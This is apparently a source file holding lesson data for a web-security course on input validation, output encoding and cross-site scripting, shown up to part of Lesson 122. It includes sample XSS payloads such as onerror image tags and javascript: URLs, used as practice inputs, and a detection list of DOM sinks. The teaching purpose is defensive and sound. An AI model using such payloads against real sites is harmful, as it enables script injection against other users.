"""Module 25 · Security and Performance (Lessons 121–125)."""
from authoring import write_lesson, write_debug
from module_02 import Q, EX
from lv2 import PR
from lv3 import DEX

SEC_NOTE = "All attack strings in these lessons are harmless practice inputs run inside the sandbox. Use them only on code you own or are authorised to test."

# ------------------------------------------------------------------ Lesson 121
L121 = {
 "number": 121,
 "openingQuestion": "Every form field, URL and API body is controlled by someone else. How do you accept that input without letting it break or take over your application?",
 "objective": "Validate input on the server with allow-lists and schemas, normalise before checking, and encode output for its context (HTML, attributes, URLs, JSON) so data is never treated as code.",
 "prerequisites": ["lesson-115", "lesson-120"], "estimatedMinutes": 50, "skills": ["security", "input-validation"],
 "starter": {"code": "function escapeHtml(text) {\n  return String(text).replace(/[&<>\"']/g, (c) => ({ \"&\": \"&amp;\", \"<\": \"&lt;\", \">\": \"&gt;\", '\"': \"&quot;\", \"'\": \"&#39;\" })[c]);\n}\nconst comment = '<img src=x onerror=\"alert(1)\">Nice post!';\nconsole.log(escapeHtml(comment));\n",
  "note": SEC_NOTE},
 "beginner": [
  "**Never trust input.** Anything from a user, a URL, a cookie, a file or another system can be wrong by accident or crafted on purpose.",
  "**Validate** input when it arrives: check type, length, format and allowed values, and reject what does not fit with a clear message. Browser validation helps users, but the **server must check again** because anyone can bypass the browser.",
  "Prefer **allow-lists** (only these values are accepted) over block-lists (these values are refused). Attackers find what a block-list forgot.",
  "**Encode output** for where it goes: text placed in HTML must have `<`, `>`, `&` and quotes escaped so the browser shows it as text instead of running it."
 ],
 "professional": [
  "Validate with a schema (Zod, Valibot, JSON Schema) at every boundary and work with the parsed, typed result afterwards, never the raw input.",
  "Normalise before validating: trim, Unicode-normalise (NFC), lower-case emails. Otherwise \"Admin\" and \"admin\" or look-alike characters slip past checks.",
  "Encoding depends on context: HTML text, HTML attributes, URLs (`encodeURIComponent`), JavaScript strings and CSS each need different escaping. Templating engines and frameworks do it by default; do not bypass them.",
  "Limit sizes everywhere (body size, string length, array length, nesting) to stop resource-exhaustion attacks, and reject unexpected fields to avoid mass-assignment bugs (`role: \"admin\"`)."
 ],
 "definitions": [
  {"term": "Input validation", "definition": "Checking that incoming data has the expected type, format and range before using it."},
  {"term": "Allow-list", "definition": "A list of permitted values; everything else is rejected."},
  {"term": "Output encoding", "definition": "Converting data so it is treated as text in its output context, such as escaping < as &lt; in HTML."},
  {"term": "Normalisation", "definition": "Converting input to a standard form (trimmed, consistent case and Unicode form) before checking it."},
  {"term": "Mass assignment", "definition": "A bug where extra fields in a request body overwrite properties the client should not control."}
 ],
 "visual": {"object": "object-094", "title": "Input sanitization lab", "caption": "Type inputs and see how validation, normalisation and context-specific encoding transform them."},
 "examples": [
  EX("allow-list", "Allow-lists beat block-lists", "A block-list misses variations; an allow-list accepts only what is known to be safe.", """
    const blockList = (s) => !/<script>/i.test(s);
    const allowList = (s) => /^[a-z0-9_-]{3,20}$/.test(s);
    for (const name of ["ada_99", "<script>x</script>", "<SCRIPT >x", "<img src=x onerror=1>", "a", "Ada Lovelace"]) {
      console.log(name.padEnd(22), "block-list:", blockList(name) ? "accept" : "reject", "| allow-list:", allowList(name) ? "accept" : "reject");
    }
   """, ["ada_99                 block-list: accept | allow-list: accept", "<script>x</script>     block-list: reject | allow-list: reject", "<SCRIPT >x             block-list: accept | allow-list: reject", "<img src=x onerror=1>  block-list: accept | allow-list: reject", "a                      block-list: accept | allow-list: reject", "Ada Lovelace           block-list: accept | allow-list: reject"], ["Trying to list every dangerous string instead of describing what is allowed."], "Allow upper-case letters by normalising with toLowerCase first.", ["allow-list", "validation"], "security", "sign-up"),
  EX("schema", "Validating with a schema", "A small schema validator checks types and ranges, strips unknown fields and returns all errors.", """
    const schema = {
      email: { type: "string", max: 254, test: (v) => /^[^\\s@]+@[^\\s@]+\\.[^\\s@]+$/.test(v), message: "must be an email" },
      age: { type: "number", min: 13, max: 120 },
      plan: { type: "string", oneOf: ["free", "pro"] }
    };
    function parse(schema, input) {
      const data = {}, errors = [];
      for (const [key, rule] of Object.entries(schema)) {
        let v = input[key];
        if (typeof v === "string") v = v.trim().normalize("NFC");
        if (typeof v !== rule.type) { errors.push(key + " must be a " + rule.type); continue; }
        if (rule.type === "string" && rule.max && v.length > rule.max) errors.push(key + " is too long");
        else if (rule.type === "number" && (v < rule.min || v > rule.max)) errors.push(key + " must be " + rule.min + "-" + rule.max);
        else if (rule.oneOf && !rule.oneOf.includes(v)) errors.push(key + " must be one of " + rule.oneOf.join(", "));
        else if (rule.test && !rule.test(v)) errors.push(key + " " + rule.message);
        else data[key] = v;
      }
      return errors.length ? { ok: false, errors } : { ok: true, data };
    }
    console.log(JSON.stringify(parse(schema, { email: " ada@example.com ", age: 36, plan: "pro", role: "admin" })));
    console.log(JSON.stringify(parse(schema, { email: "nope", age: "36", plan: "gold" })));
   """, ["{\"ok\":true,\"data\":{\"email\":\"ada@example.com\",\"age\":36,\"plan\":\"pro\"}}", "{\"ok\":false,\"errors\":[\"email must be an email\",\"age must be a number\",\"plan must be one of free, pro\"]}"], ["Passing the raw request body (with role: \"admin\") straight to the database."], "Add an optional field that may be missing.", ["schema validation", "mass assignment"], "security", "sign-up", difficulty="intermediate"),
  EX("contexts", "Encoding depends on context", "The same value needs different encoding in HTML text, an attribute, a URL and JSON.", """
    const value = `Tom & "Jerry" <b>'s</b>`;
    const html = (s) => s.replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]);
    console.log("HTML text: <p>" + html(value) + "</p>");
    console.log('attribute: <input value="' + html(value) + '">');
    console.log("URL:       /search?q=" + encodeURIComponent(value));
    console.log("JSON:      " + JSON.stringify({ q: value }));
   """, ["HTML text: <p>Tom &amp; &quot;Jerry&quot; &lt;b&gt;&#39;s&lt;/b&gt;</p>", "attribute: <input value=\"Tom &amp; &quot;Jerry&quot; &lt;b&gt;&#39;s&lt;/b&gt;\">", "URL:       /search?q=Tom%20%26%20%22Jerry%22%20%3Cb%3E's%3C%2Fb%3E", "JSON:      {\"q\":\"Tom & \\\"Jerry\\\" <b>'s</b>\"}"], ["Using HTML escaping for a URL, or URL encoding for HTML."], "Add escaping for a value placed inside a <script> block as JSON (escape <).", ["output encoding", "contexts"], "security", "search", difficulty="intermediate"),
  EX("normalise", "Normalise before you compare", "Look-alike and differently encoded strings can pass a naive uniqueness check.", """
    const taken = new Set(["admin", "ada@example.com", "café"]);
    const naive = (s) => taken.has(s);
    const careful = (s) => taken.has(s.normalize("NFC").trim().toLowerCase());
    const attempts = ["Admin", " ada@example.com", "cafe\\u0301", "ADA@EXAMPLE.COM"];
    for (const a of attempts) console.log(JSON.stringify(a).padEnd(22), "naive taken:", naive(a), "| careful taken:", careful(a));
   """, ["\"Admin\"                naive taken: false | careful taken: true", "\" ada@example.com\"     naive taken: false | careful taken: true", "\"cafe\u0301\"                naive taken: false | careful taken: true", "\"ADA@EXAMPLE.COM\"      naive taken: false | careful taken: true"], ["Storing user names exactly as typed and comparing them without normalising."], "Also reject names that contain invisible characters such as \\u200b.", ["Unicode normalisation", "uniqueness"], "security", "accounts", difficulty="advanced")
 ],
 "exercises": [
  {"type": "A", "slug": "server-check", "title": "The server must check too", "objective": "Add server-side validation that does not rely on the browser.",
   "starter": """
    // The HTML form has min="1" max="10" on the quantity field, so the developer trusted it.
    function addToCart(body) {
      const qty = Number(body.qty);
      return "Added " + qty + " × " + body.sku;
    }
    console.log(addToCart({ sku: "pen", qty: "2" }));
    console.log(addToCart({ sku: "pen", qty: "-50" }));
   """,
   "prediction": {"question": "What does the second call print?", "options": ["An error", "Added -50 × pen", "Added 1 × pen", "Nothing"], "answer": 1, "explanation": "A request sent without the form (with curl or DevTools) skips the browser's min and max."},
   "instructions": ["Predict, then run.", "Reject anything that is not a whole number from 1 to 10 with `Invalid quantity`.", "Press **Run Tests**."],
   "sampleInput": "qty 2 and qty -50", "expectedOutput": "Added 2 × pen\nInvalid quantity",
   "hints": ["Who can send this request?", "Check Number.isInteger and the range.", "if (!Number.isInteger(qty) || qty < 1 || qty > 10) return \"Invalid quantity\";"],
   "solution": """
    function addToCart(body) {
      const qty = Number(body.qty);
      if (!Number.isInteger(qty) || qty < 1 || qty > 10) return "Invalid quantity";
      return "Added " + qty + " × " + body.sku;
    }
    console.log(addToCart({ sku: "pen", qty: "2" }));
    console.log(addToCart({ sku: "pen", qty: "-50" }));
   """,
   "tests": [{"name": "Validates on the server", "kind": "output", "expect": ["Added 2 × pen", "Invalid quantity"]}, {"name": "Decimals rejected", "kind": "value", "expr": "addToCart({ sku: \"x\", qty: \"1.5\" })", "expect": "Invalid quantity"}, {"name": "Text rejected", "kind": "value", "expr": "addToCart({ sku: \"x\", qty: \"lots\" })", "expect": "Invalid quantity"}]},
  {"type": "B", "slug": "escape-html", "title": "Escape for HTML", "objective": "Write an HTML escaping function and use it to build safe markup.",
   "starter": """
    // escapeHtml(value) converts value to a string and replaces & < > " ' with &amp; &lt; &gt; &quot; &#39;
    // renderComment({ author, text }) returns '<li><b>AUTHOR</b>: TEXT</li>' with both parts escaped.
    console.log(renderComment({ author: "Eve<script>", text: 'Click <a href="x">here</a> & win' }));
   """,
   "instructions": ["Write `escapeHtml` and `renderComment`.", "Escape & first or use a single replace with a lookup table.", "Press **Run Tests**."],
   "sampleInput": "a comment with markup", "expectedOutput": "<li><b>Eve&lt;script&gt;</b>: Click &lt;a href=&quot;x&quot;&gt;here&lt;/a&gt; &amp; win</li>",
   "hints": ["One regex: /[&<>\"']/g with a lookup object.", "String(value) handles numbers and null.", "return `<li><b>${escapeHtml(author)}</b>: ${escapeHtml(text)}</li>`;"],
   "solution": """
    const MAP = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };
    const escapeHtml = (value) => String(value).replace(/[&<>"']/g, (c) => MAP[c]);
    const renderComment = ({ author, text }) => `<li><b>${escapeHtml(author)}</b>: ${escapeHtml(text)}</li>`;
    console.log(renderComment({ author: "Eve<script>", text: 'Click <a href="x">here</a> & win' }));
   """,
   "tests": [{"name": "Renders safely", "kind": "output", "expect": ["<li><b>Eve&lt;script&gt;</b>: Click &lt;a href=&quot;x&quot;&gt;here&lt;/a&gt; &amp; win</li>"]},
             {"name": "No double escaping order bug", "kind": "value", "expr": "escapeHtml(\"&lt;\")", "expect": "&amp;lt;"},
             {"name": "Numbers", "kind": "value", "expr": "escapeHtml(42)", "expect": "42"}]},
  {"type": "C", "slug": "profile-update", "title": "A safe profile update", "objective": "Validate and filter a profile update so only allowed fields change.",
   "starter": """
    // updateProfile(user, body) returns { ok: true, user: newUser } or { ok: false, errors: [...] }
    //   Allowed fields only: displayName (string, 1-40 chars after trim), bio (string, max 160), website (optional, must start with https://)
    //   Any other field in body -> error "<field> cannot be changed"
    //   Strings are trimmed. The original user object must not be mutated.
    const user = { id: 7, role: "member", displayName: "Ada", bio: "", website: null };
    console.log(JSON.stringify(updateProfile(user, { displayName: "  Ada L. ", bio: "Engineer", website: "https://ada.example" })));
    console.log(JSON.stringify(updateProfile(user, { role: "admin", website: "javascript:alert(1)" })));
    console.log(user.displayName, user.role);
   """,
   "instructions": ["Write `updateProfile(user, body)`.", "Collect all errors.", "Press **Run Tests**."],
   "sampleInput": "a valid and a malicious update", "expectedOutput": "{\"ok\":true,\"user\":{\"id\":7,\"role\":\"member\",\"displayName\":\"Ada L.\",\"bio\":\"Engineer\",\"website\":\"https://ada.example\"}}\n{\"ok\":false,\"errors\":[\"role cannot be changed\",\"website must start with https://\"]}\nAda member",
   "hints": ["Loop over Object.entries(body) and check each key against the allowed list.", "Build changes in a new object, then return { ...user, ...changes }.", "Check website with startsWith(\"https://\")."],
   "solution": """
    function updateProfile(user, body) {
      const errors = [], changes = {};
      for (const [key, raw] of Object.entries(body)) {
        const value = typeof raw === "string" ? raw.trim() : raw;
        if (key === "displayName") {
          if (typeof value !== "string" || value.length < 1 || value.length > 40) errors.push("displayName must be 1-40 characters"); else changes.displayName = value;
        } else if (key === "bio") {
          if (typeof value !== "string" || value.length > 160) errors.push("bio must be at most 160 characters"); else changes.bio = value;
        } else if (key === "website") {
          if (value === null || value === "") changes.website = null;
          else if (typeof value !== "string" || !value.startsWith("https://")) errors.push("website must start with https://"); else changes.website = value;
        } else errors.push(key + " cannot be changed");
      }
      return errors.length ? { ok: false, errors } : { ok: true, user: { ...user, ...changes } };
    }
    const user = { id: 7, role: "member", displayName: "Ada", bio: "", website: null };
    console.log(JSON.stringify(updateProfile(user, { displayName: "  Ada L. ", bio: "Engineer", website: "https://ada.example" })));
    console.log(JSON.stringify(updateProfile(user, { role: "admin", website: "javascript:alert(1)" })));
    console.log(user.displayName, user.role);
   """,
   "tests": [{"name": "Filters and validates", "kind": "output", "expect": ["{\"ok\":true,\"user\":{\"id\":7,\"role\":\"member\",\"displayName\":\"Ada L.\",\"bio\":\"Engineer\",\"website\":\"https://ada.example\"}}", "{\"ok\":false,\"errors\":[\"role cannot be changed\",\"website must start with https://\"]}", "Ada member"]},
             {"name": "Empty display name", "kind": "value", "expr": "updateProfile({ displayName: \"A\" }, { displayName: \"   \" }).ok", "expect": False}]}
 ],
 "prediction": {"code": "const input = \"<b>hi</b>\";\nconst safe = input.replace(/</g, \"&lt;\");\nconsole.log(safe, safe.length);\n", "question": "What is printed?", "options": ["<b>hi</b> 9", "&lt;b>hi&lt;/b> 15", "&lt;b&gt;hi&lt;/b&gt; 21", "hi 2"], "answer": 1, "explanation": "Only < was replaced (6 extra characters); > is left alone."},
 "debugging": "debug-121",
 "scenario": {"title": "A sign-up form under attack", "text": "Bots post thousands of sign-ups with 10,000-character names, emails with HTML and extra fields like isAdmin. The server's schema rejects oversized and malformed values, strips unknown fields and lower-cases emails, so the database only ever sees clean, expected data.", "code": "const body = { name: \"x\".repeat(10000), isAdmin: true };\nconsole.log(body.name.length > 100 ? \"rejected: name too long\" : \"ok\");\n"},
 "quiz": [
  Q("q-121-1", "Concept", "Why validate on the server if the form already has validation?", ["It is faster", "Requests can be sent without the form", "Browsers forget rules", "It is not needed"], 1, ["No.", "Correct.", "No.", "It is essential."]),
  Q("q-121-2", "Concept", "Which is more robust?", ["A block-list of bad values", "An allow-list of good values", "Both are equal", "Neither"], 1, ["Misses variations.", "Correct.", "No.", "Allow-lists work."]),
  Q("q-121-3", "Concept", "What does &lt; display as in HTML?", ["&lt;", "<", "Nothing", "lt"], 1, ["It is decoded.", "Correct: shown as text.", "No.", "No."]),
  Q("q-121-4", "Identify the bug", "A sign-up handler saves req.body directly; a user sends role: \"admin\". What happened?", ["XSS", "Mass assignment", "SQL injection", "CSRF"], 1, ["No.", "Correct: pick allowed fields only.", "No.", "No."]),
  Q("q-121-5", "Concept", "Which function encodes a value for a URL query?", ["escapeHtml", "encodeURIComponent", "JSON.stringify", "btoa"], 1, ["Wrong context.", "Correct.", "Wrong context.", "That is Base64."]),
  Q("q-121-6", "Compare two solutions", "Validate first and then trim, or trim and normalise first and then validate?", ["Validate first", "Normalise first", "Either", "Neither"], 1, ["\" admin\" may pass a check it should fail.", "Correct.", "Order matters.", "Both steps matter."])
 ],
 "summary": ["Treat all input as untrusted and validate it on the server.", "Use allow-lists and schemas; reject unknown fields.", "Normalise before checking.", "Encode output for its exact context."],
 "relatedProject": "project-48", "next": "lesson-122",
 "prompts": PR("input validation and output encoding", "Explain validation and output encoding using airport baggage checks and labels as the analogy.", "Give me five inputs and contexts and ask how each should be encoded.", "Users with apostrophes in their names break my HTML page.", "Give me three validation exercises with fictional form data, including malicious inputs.", "Review my request handler for missing server-side checks, unknown fields and unencoded output.")
}
D121 = {"id": "debug-121", "slug": "escape-order", "lesson": "lesson-121", "level": 5, "category": "Security", "title": "Comments show &amp;lt; instead of <", "env": "worker",
 "problem": "A comment containing < shows as &amp;lt; on the page. The escaping function encodes its own output.",
 "reproduce": ["Press **Run Code**.", "Follow the string through each replace.", "Check which replace runs last."],
 "expected": "a &lt; b &amp;&amp; c", "actual": "a &amp;lt; b &amp;&amp; c",
 "broken": """
  function escapeHtml(s) {
    return s.replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/&/g, "&amp;");
  }
  console.log(escapeHtml("a < b && c"));
 """,
 "fixed": """
  function escapeHtml(s) {
    return s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }
  console.log(escapeHtml("a < b && c"));
 """,
 "hints": ["What does the & replace do to &lt;?", "The & in the newly added entity is escaped again.", "Replace & first (or use one regex with a lookup table)."],
 "tests": [{"name": "Escapes once", "kind": "output", "expect": ["a &lt; b &amp;&amp; c"]}],
 "rootCause": "The & replacement ran after < and > had been converted to entities, so it escaped the & in &lt; a second time.",
 "prevention": ["Escape & first, or use a single regex with a lookup table.", "Use the framework's built-in escaping.", "Test escaping with inputs that contain &, < and quotes together."]}

# ------------------------------------------------------------------ Lesson 122
XSS_HTML = '<form id="f"><input id="msg" value="<img src=x onerror=&quot;window.hacked=1&quot;>Hello"><button>Post</button></form>\n<ul id="wall"></ul>'
L122 = {
 "number": 122,
 "openingQuestion": "A single comment field can let an attacker run JavaScript in every visitor's browser. Which DOM APIs open that door, and which keep it shut?",
 "objective": "Recognise cross-site scripting (XSS), use safe DOM APIs (textContent, createElement, setAttribute with validated URLs), sanitise HTML when it is truly needed, and apply Content Security Policy.",
 "prerequisites": ["lesson-121", "lesson-055"], "estimatedMinutes": 55, "skills": ["security", "xss"],
 "starter": {"code": "const wall = document.querySelector(\"#wall\");\nconst message = document.querySelector(\"#msg\").value;\nconst li = document.createElement(\"li\");\nli.textContent = message;          // shown as text, never run\nwall.append(li);\nconsole.log(\"items:\", wall.children.length, \"| images created:\", wall.querySelectorAll(\"img\").length);\n",
  "env": "dom", "html": XSS_HTML,
  "note": SEC_NOTE + " The page here is a sandboxed preview, so nothing can escape it."},
 "beginner": [
  "**Cross-site scripting (XSS)** happens when text from an attacker is inserted into a page as HTML, and the browser runs script inside it, for example an `onerror` attribute on an image.",
  "The script then runs with the page's permissions: it can read what the user sees, act as the user and send data to the attacker.",
  "`textContent` (and `createTextNode`) always treat values as plain text. `innerHTML`, `outerHTML`, `insertAdjacentHTML` and `document.write` parse HTML and are dangerous with untrusted data.",
  "Build elements with `document.createElement` and set text with `textContent`. That one habit prevents most DOM-based XSS."
 ],
 "professional": [
  "Links need care too: `a.href = userUrl` can be `javascript:...`. Parse with `new URL()` and allow only `https:` (and maybe `mailto:`).",
  "When rich HTML is genuinely needed (a comment editor), sanitise it with a proven library such as DOMPurify, configured with an allow-list of tags and attributes. Never write your own regex sanitiser.",
  "A **Content Security Policy** header (`script-src 'self'`) blocks inline scripts and event-handler attributes as a second line of defence. **Trusted Types** can make dangerous sinks refuse plain strings.",
  "Frameworks (React, Vue, Svelte) escape by default; the risky escape hatches are `dangerouslySetInnerHTML`, `v-html` and `{@html}`. Search for them in code review."
 ],
 "definitions": [
  {"term": "XSS", "definition": "Cross-site scripting: injecting script into a page that other users load."},
  {"term": "Sink", "definition": "An API that turns a string into code or markup, such as innerHTML or eval."},
  {"term": "Sanitiser", "definition": "A library that removes dangerous elements and attributes from HTML using an allow-list."},
  {"term": "Content Security Policy", "definition": "A response header that restricts where scripts and other resources may load from."},
  {"term": "Stored XSS", "definition": "XSS where the malicious input is saved (for example as a comment) and shown to other users."}
 ],
 "visual": {"object": "object-095", "title": "XSS prevention explorer", "caption": "Insert the same hostile string with different DOM APIs and see which ones turn it into live elements."},
 "examples": [
  DEX("text-vs-html", "textContent versus innerHTML", "The same hostile string becomes plain text with textContent and a live image element with innerHTML.", '<div id="safe"></div><div id="unsafe"></div>', """
    const hostile = '<img src="data:," onerror="window.ranXss = true">Hi';
    document.querySelector("#safe").textContent = hostile;
    document.querySelector("#unsafe").innerHTML = hostile;
    console.log("safe images:", document.querySelectorAll("#safe img").length);
    console.log("unsafe images:", document.querySelectorAll("#unsafe img").length);
    console.log("safe shows:", document.querySelector("#safe").textContent.slice(0, 12));
   """, ["safe images: 0", "unsafe images: 1", "safe shows: <img src=\"da"], ["Using innerHTML to insert user names because it is shorter."], "Replace the innerHTML line with createElement and textContent.", ["textContent", "innerHTML", "XSS"], "security", "comments"),
  DEX("safe-link", "Safe links from user URLs", "Parse the URL and allow only http(s); javascript: URLs are refused.", '<ul id="links"></ul>', """
    function safeHref(input) {
      try {
        const url = new URL(input, "https://example.com");
        return ["https:", "http:"].includes(url.protocol) ? url.href : null;
      } catch { return null; }
    }
    const list = document.querySelector("#links");
    for (const input of ["https://ada.example/blog", "javascript:alert(1)", "  JavaScript:alert(1)", "/about", "data:text/html,<b>x</b>"]) {
      const li = document.createElement("li");
      const href = safeHref(input);
      if (href) { const a = document.createElement("a"); a.href = href; a.textContent = input.trim(); a.rel = "noopener noreferrer"; li.append(a); }
      else li.textContent = "blocked: " + input.trim();
      list.append(li);
    }
    for (const li of list.children) console.log(li.querySelector("a") ? "link -> " + li.querySelector("a").getAttribute("href") : li.textContent);
   """, ["link -> https://ada.example/blog", "blocked: javascript:alert(1)", "blocked: JavaScript:alert(1)", "link -> https://example.com/about", "blocked: data:text/html,<b>x</b>"], ["Checking url.startsWith(\"javascript:\"), which misses upper case and leading spaces."], "Also allow mailto: links.", ["URL validation", "javascript: URLs"], "security", "profiles", difficulty="intermediate"),
  DEX("template-safe", "Rendering a list safely", "Build each row with elements and text nodes; no HTML strings are involved.", '<table><tbody id="rows"></tbody></table>', """
    const reviews = [{ user: "Ada", stars: 5, text: "Great <b>lamp</b>!" }, { user: "<script>Eve</script>", stars: 1, text: "\\"><img src=x onerror=alert(1)>" }];
    const tbody = document.querySelector("#rows");
    for (const r of reviews) {
      const tr = document.createElement("tr");
      for (const value of [r.user, "★".repeat(r.stars), r.text]) { const td = document.createElement("td"); td.textContent = value; tr.append(td); }
      tbody.append(tr);
    }
    console.log("rows:", tbody.rows.length, "| elements inside cells:", tbody.querySelectorAll("td *").length);
    console.log(tbody.rows[1].cells[0].textContent);
   """, ["rows: 2 | elements inside cells: 0", "<script>Eve</script>"], ["Building rows with template strings and innerHTML."], "Add a delete button per row with a data-id attribute.", ["createElement", "safe rendering"], "security", "reviews", difficulty="intermediate"),
  DEX("allow-list-sanitiser", "How sanitisers work", "A tiny allow-list sanitiser parses HTML with DOMParser and keeps only safe tags without attributes. Real projects should use DOMPurify.", '<div id="out"></div>', """
    const ALLOWED = new Set(["B", "I", "EM", "STRONG", "P", "BR"]);
    function sanitise(html) {
      const doc = new DOMParser().parseFromString(html, "text/html");
      const clean = (node) => {
        for (const child of [...node.childNodes]) {
          if (child.nodeType === Node.ELEMENT_NODE) {
            if (!ALLOWED.has(child.tagName)) { child.replaceWith(document.createTextNode(child.textContent)); continue; }
            for (const attr of [...child.attributes]) child.removeAttribute(attr.name);
            clean(child);
          } else if (child.nodeType !== Node.TEXT_NODE) child.remove();
        }
      };
      clean(doc.body);
      return doc.body.innerHTML;
    }
    const out = sanitise('<p onclick="steal()">Hello <b>world</b><img src=x onerror=alert(1)><script>bad()</script></p>');
    document.querySelector("#out").innerHTML = out;
    console.log(out);
   """, ["<p>Hello <b>world</b>bad()</p>"], ["Writing a regex that removes <script> and assuming the HTML is now safe."], "Allow <a> with an https href only.", ["sanitising", "DOMParser", "allow-list"], "security", "rich text", difficulty="advanced")
 ],
 "exercises": [
  {"type": "A", "slug": "fix-innerhtml", "title": "Replace innerHTML", "objective": "Render a user's message without creating elements from it.", "env": "dom", "html": XSS_HTML, "css": "",
   "starter": """
    const wall = document.querySelector("#wall");
    const message = document.querySelector("#msg").value;
    wall.innerHTML += "<li>" + message + "</li>";
    console.log("images on the wall:", wall.querySelectorAll("img").length);
   """,
   "prediction": {"question": "How many images end up on the wall?", "options": ["0", "1", "2", "An error"], "answer": 1, "explanation": "innerHTML parses the message, creating an <img> with an onerror handler."},
   "instructions": ["Predict, then run.", "Create the li with createElement and set textContent instead.", "Press **Run Tests**."],
   "sampleInput": "a message containing an <img> tag", "expectedOutput": "images on the wall: 0",
   "hints": ["Which property treats the value as text?", "Avoid innerHTML entirely here.", "const li = document.createElement(\"li\"); li.textContent = message; wall.append(li);"],
   "solution": """
    const wall = document.querySelector("#wall");
    const message = document.querySelector("#msg").value;
    const li = document.createElement("li");
    li.textContent = message;
    wall.append(li);
    console.log("images on the wall:", wall.querySelectorAll("img").length);
   """,
   "tests": [{"name": "No elements from input", "kind": "output", "expect": ["images on the wall: 0"]}, {"name": "No innerHTML", "kind": "check", "code": "return !/innerHTML/.test(__jspa.source);"}, {"name": "Message shown as text", "kind": "value", "expr": "document.querySelector(\"#wall li\").textContent.startsWith(\"<img\")", "expect": True}]},
  {"type": "B", "slug": "safe-card", "title": "A safe profile card", "objective": "Build a profile card from untrusted data with safe DOM APIs.", "env": "dom", "html": '<div id="cards"></div>', "css": "",
   "starter": """
    // renderCard(profile) returns an <article class="card"> containing:
    //   <h3> with the name as text, <p> with the bio as text,
    //   an <a> with the website ONLY if it is a valid https: URL (text "Website"), otherwise no link at all.
    // Use createElement and textContent only.
    const cards = document.querySelector("#cards");
    cards.append(renderCard({ name: "Ada <b>L</b>", bio: "Writes <script>code</script>", website: "https://ada.example" }));
    cards.append(renderCard({ name: "Eve", bio: "hi", website: "javascript:alert(1)" }));
    console.log(cards.querySelectorAll("a").length, cards.querySelectorAll("b, script").length, cards.querySelector("h3").textContent);
   """,
   "instructions": ["Write `renderCard(profile)`.", "Validate the website with new URL() inside try/catch.", "Press **Run Tests**."],
   "sampleInput": "two profiles", "expectedOutput": "1 0 Ada <b>L</b>",
   "hints": ["const card = document.createElement(\"article\"); card.className = \"card\";", "new URL(website).protocol === \"https:\"", "Append the link only when the check passes."],
   "solution": """
    function renderCard({ name, bio, website }) {
      const card = document.createElement("article");
      card.className = "card";
      const h3 = document.createElement("h3"); h3.textContent = name;
      const p = document.createElement("p"); p.textContent = bio;
      card.append(h3, p);
      let ok = false;
      try { ok = new URL(website).protocol === "https:"; } catch {}
      if (ok) { const a = document.createElement("a"); a.href = website; a.textContent = "Website"; card.append(a); }
      return card;
    }
    const cards = document.querySelector("#cards");
    cards.append(renderCard({ name: "Ada <b>L</b>", bio: "Writes <script>code</script>", website: "https://ada.example" }));
    cards.append(renderCard({ name: "Eve", bio: "hi", website: "javascript:alert(1)" }));
    console.log(cards.querySelectorAll("a").length, cards.querySelectorAll("b, script").length, cards.querySelector("h3").textContent);
   """,
   "tests": [{"name": "Safe cards", "kind": "output", "expect": ["1 0 Ada <b>L</b>"]}, {"name": "No HTML sinks", "kind": "check", "code": "return !/innerHTML|insertAdjacentHTML|outerHTML/.test(__jspa.source);"}, {"name": "Missing website", "kind": "value", "expr": "renderCard({ name: \"x\", bio: \"y\" }).querySelectorAll(\"a\").length", "expect": 0}]},
  {"type": "C", "slug": "find-sinks", "title": "Scan code for XSS sinks", "objective": "Write a reviewer tool that flags dangerous DOM sinks in source code.",
   "starter": """
    // findSinks(source) returns an array of "line N: <sink>" for each line that uses one of:
    //   innerHTML =, outerHTML =, insertAdjacentHTML(, document.write(, eval(, new Function(, setTimeout("  (a string argument)
    // Lines that are comments (trimmed line starts with //) are ignored. Use the sink names exactly as listed (without "(" or " =").
    const code = [
      "const el = document.querySelector('#out');",
      "el.innerHTML = userInput;",
      "// el.innerHTML = old code",
      "el.textContent = userInput;",
      "setTimeout(\\"update()\\", 100);",
      "setTimeout(update, 100);",
      "list.insertAdjacentHTML('beforeend', row);"
    ].join("\\n");
    for (const hit of findSinks(code)) console.log(hit);
   """,
   "instructions": ["Write `findSinks(source)` with a list of { name, re } rules.", "Press **Run Tests**."],
   "sampleInput": "seven lines of code", "expectedOutput": "line 2: innerHTML\nline 5: setTimeout\nline 7: insertAdjacentHTML",
   "hints": ["Rules like { name: \"innerHTML\", re: /\\.innerHTML\\s*=/ }.", "setTimeout with a string: /setTimeout\\(\\s*[\"'`]/", "Skip lines where line.trim().startsWith(\"//\")."],
   "solution": """
    const RULES = [
      { name: "innerHTML", re: /\\.innerHTML\\s*=(?!=)/ },
      { name: "outerHTML", re: /\\.outerHTML\\s*=(?!=)/ },
      { name: "insertAdjacentHTML", re: /insertAdjacentHTML\\s*\\(/ },
      { name: "document.write", re: /document\\.write\\s*\\(/ },
      { name: "eval", re: /\\beval\\s*\\(/ },
      { name: "new Function", re: /new\\s+Function\\s*\\(/ },
      { name: "setTimeout", re: /setTimeout\\(\\s*["'`]/ }
    ];
    function findSinks(source) {
      const hits = [];
      source.split("\\n").forEach((line, i) => {
        if (line.trim().startsWith("//")) return;
        for (const rule of RULES) if (rule.re.test(line)) hits.push("line " + (i + 1) + ": " + rule.name);
      });
      return hits;
    }
    const code = [
      "const el = document.querySelector('#out');",
      "el.innerHTML = userInput;",
      "// el.innerHTML = old code",
      "el.textContent = userInput;",
      "setTimeout(\\"update()\\", 100);",
      "setTimeout(update, 100);",
      "list.insertAdjacentHTML('beforeend', row);"
    ].join("\\n");
    for (const hit of findSinks(code)) console.log(hit);
   """,
   "tests": [{"name": "Finds the sinks", "kind": "output", "expect": ["line 2: innerHTML", "line 5: setTimeout", "line 7: insertAdjacentHTML"]},
             {"name": "eval and document.write", "kind": "value", "expr": "findSinks(\"eval(x)\\ndocument.write(y)\").join(\"|\")", "expect": "line 1: eval|line 2: document.write"},
             {"name": "Reading innerHTML is fine", "kind": "value", "expr": "findSinks(\"if (el.innerHTML === '') go();\").length", "expect": 0}]}
 ],
